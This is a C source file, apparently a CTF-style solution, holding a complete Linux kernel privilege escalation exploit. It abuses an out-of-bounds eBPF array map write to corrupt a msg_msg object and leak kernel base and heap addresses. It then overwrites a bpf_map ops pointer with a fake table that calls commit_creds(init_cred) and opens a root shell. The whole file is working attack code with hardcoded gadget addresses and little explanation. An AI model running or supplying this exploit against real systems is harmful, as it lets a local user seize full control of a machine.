#define _GNU_SOURCE
#include <linux/bpf.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ipc.h>
#include <sys/msg.h>
#include <sys/syscall.h>
#include <unistd.h>

#define KERNEL_BASE_DEFAULT 0xffffffff81000000ul
#define KOFFSET(addr) ((uint64_t)(addr) - KERNEL_BASE_DEFAULT)
#define KADDR(addr)   (kbase + KOFFSET(addr))

/* --- Addresses & Gadgets --- */
uint64_t kbase = 0;
uint64_t kheap = 0;

#define COMMIT_CREDS      KADDR(0xffffffff81070630ul)
#define INIT_CRED         KADDR(0xffffffff81c22e00ul)
#define ARRAY_MAP_OPS     KADDR(0xffffffff81811320ul)
#define ARRAY_MAP_FREE    KADDR(0xffffffff810fc290ul)

#define WORK_FOR_CPU_FN   KADDR(0xffffffff81063070ul)
/* --------------------------- */

#define BIG_ENOUGH 0x1000
#define CORRUPT_M_TS_SIZE 0x800

#define MTEXT_SIZE (0x400 - 0x30)    // kmalloc-1k
struct msg_msg {
        long mtype;
        char mtext[MTEXT_SIZE];
};

/* --- Helpers --- */
#define pr(...) fprintf(stderr, __VA_ARGS__)

__attribute__((constructor)) void setup(void)
{
        setbuf(stdin, NULL);
        setbuf(stdout, NULL);
        setbuf(stderr, NULL);

        cpu_set_t set;
        CPU_ZERO(&set);
        CPU_SET(0, &set);
        sched_setaffinity(0, sizeof(set), &set); // allocate on CPU0
}
/* --------------- */

static int bpf_syscall(enum bpf_cmd cmd, union bpf_attr *attr)
{
        return syscall(__NR_bpf, cmd, attr, sizeof(*attr));
}

static int create_map(void)
{
        union bpf_attr attr = {0};

        attr.map_type = BPF_MAP_TYPE_ARRAY;
        attr.key_size = sizeof(uint32_t);
        attr.value_size = sizeof(uint64_t);
        attr.max_entries = 36;

        return bpf_syscall(BPF_MAP_CREATE, &attr);
}

static int update_map(int fd, uint32_t key, uint64_t value)
{
        union bpf_attr attr = {0};
        attr.map_fd = fd;
        attr.key = (uint64_t)(uintptr_t)&key;
        attr.value = (uint64_t)(uintptr_t)&value;
        attr.flags = BPF_ANY;

        return bpf_syscall(BPF_MAP_UPDATE_ELEM, &attr);
}

static int alloc_msg1k(char *buf)
{
        int msqid = msgget(IPC_PRIVATE, 0600 | IPC_CREAT);
        if (msqid < 0) {
                perror("msgget");
                return -1;
        }

        struct msg_msg msg = {
                .mtype = 1,
        };

        if (buf == NULL) {
                memset(msg.mtext, 'A', sizeof(msg.mtext));
        } else {
                memcpy(msg.mtext, buf, sizeof(msg.mtext));
        }

        if (msgsnd(msqid, &msg, sizeof(msg.mtext), 0) < 0) {
                perror("msgsnd");
                msgctl(msqid, IPC_RMID, NULL);
                return -1;
        }

        return msqid;
}

static int read_msg1k(int msqid, void *out)
{
        char *buf = calloc(1, BIG_ENOUGH);

        ssize_t n = msgrcv(msqid, buf, CORRUPT_M_TS_SIZE, 0, IPC_NOWAIT | MSG_COPY | MSG_NOERROR);
        if (n < 0) {
                perror("msgrcv");
                return -1;
        }

        memcpy(out, buf, BIG_ENOUGH);
        return (int)n;
}

static int free_msg1k(int msqid)
{
        char *buf = calloc(1, BIG_ENOUGH);

        ssize_t n = msgrcv(msqid, buf, CORRUPT_M_TS_SIZE, 0, IPC_NOWAIT | MSG_NOERROR);
        if (n < 0) {
                perror("msgrcv");
                return -1;
        }

        return (int)n;
}

static void oob_write(int mapfd, uint32_t idx, uint64_t value)
{
        uint32_t key = idx;                     // OOB idx
        uint64_t val = value;     // value to write
        if (update_map(mapfd, key, val) < 0) {
                perror("BPF_MAP_UPDATE_ELEM");
                close(mapfd);
                exit(EXIT_FAILURE);
        }
}

static void resolve_kbase(char *buf)
{
        uint64_t leaked_array_map_ops = ((uint64_t *)buf)[0x7b];
        kbase = leaked_array_map_ops - ARRAY_MAP_OPS;

        kheap = (((uint64_t*)buf)[0x8a]) - 0x70;

        pr("[+] kbase:             %#lx\n", kbase);
        pr("[+] kheap:             %#lx\n", kheap);
        pr("[+] ARRAY_MAP_OPS:     %#lx\n", ARRAY_MAP_OPS);
        pr("[+] ARRAY_MAP_FREE:    %#lx\n", ARRAY_MAP_FREE);
        pr("[+] WORK_FOR_CPU_FN:   %#lx\n", WORK_FOR_CPU_FN);
}

int main(void)
{
        char *buf = NULL;

        // 1.   Empty the current slab so we can use a newly fresh allocated slab
        // 1.1. Prepare 3 objects in this order: ebpf array map -- msg_msg -- ebpf array map
        int emptyid1 = alloc_msg1k(buf);
        int emptyid2 = alloc_msg1k(buf);

        int mapfd = create_map();
        if (mapfd < 0) {
                perror("BPF_MAP_CREATE");
                return EXIT_FAILURE;
        }

        buf = NULL;
        int msqid = alloc_msg1k(buf);
        if (msqid < 0) return EXIT_FAILURE;

        int map_leakfd = create_map();
        if (map_leakfd < 0) {
                perror("BPF_MAP_CREATE");
                return EXIT_FAILURE;
        }
        // ===========================================================


        // 2. OOB Write to msg_msg.m_ts to get kbase leak & kheap leak
        oob_write(mapfd, 100, CORRUPT_M_TS_SIZE);       // msg_msg.m_ts
        pr("[*] msg_msg.m_ts overwritten to %#x\n", CORRUPT_M_TS_SIZE);
        // ===========================================================


        // 3. Receive msg, parse kernel leak, and resolve kernel base
        buf = calloc(1, BIG_ENOUGH);
        if (!buf) {
                perror("calloc");
                return EXIT_FAILURE;
        }

        int n = read_msg1k(msqid, buf);
        if (n < 0) return EXIT_FAILURE;
        printf("[+] Received %d bytes from msgrcv\n", n);
        // hexdump(buf, BIG_ENOUGH);

        resolve_kbase(buf);
        // ===========================================================


        // 4.  Clean up all objects except the first ebpf array map, we need the first array map to perform subsequent oobw
        close(map_leakfd);
        free_msg1k(msqid);

        // 4.1 Reallocate ebpf array map next to the mapfd, will be later targeted to overwrite the array_map_ops pointer
        int map_victimfd = create_map();
        if (map_victimfd < 0) {
                perror("BPF_MAP_CREATE");
                return EXIT_FAILURE;
        }

        // 4.2 Serves as a fake function pointer table for array_map_ops
        memset(buf, 0x0, BIG_ENOUGH);
        (((uint64_t*)buf)[2]) = WORK_FOR_CPU_FN;
        (((uint64_t*)buf)[3]) = ARRAY_MAP_FREE;
        int msqid2 = alloc_msg1k(buf);
        if (msqid2 < 0) return EXIT_FAILURE;
        // ===========================================================


        // 5. Overwrite bpf_map_ops to fake table on msg_msg.mtext (msqid2)
        oob_write(mapfd, 97, kheap + 0x30);     // 97 = bpf_map->ops
        oob_write(mapfd, 101, COMMIT_CREDS);    // 101 = commit_creds
        oob_write(mapfd, 102, INIT_CRED);       // 102 = init_cred
        // ===========================================================


        // 6. Close victim bpf array map to trigger cleanups
        close(map_victimfd);
        // ===========================================================


        // 7. Should be root when returning to userland :)
        if (getuid() == 0) {
                pr("[+] Root babyyy...");
                system("/bin/sh");
        } else {
                pr("[!] Try again :(");
        }

        return EXIT_SUCCESS;
}

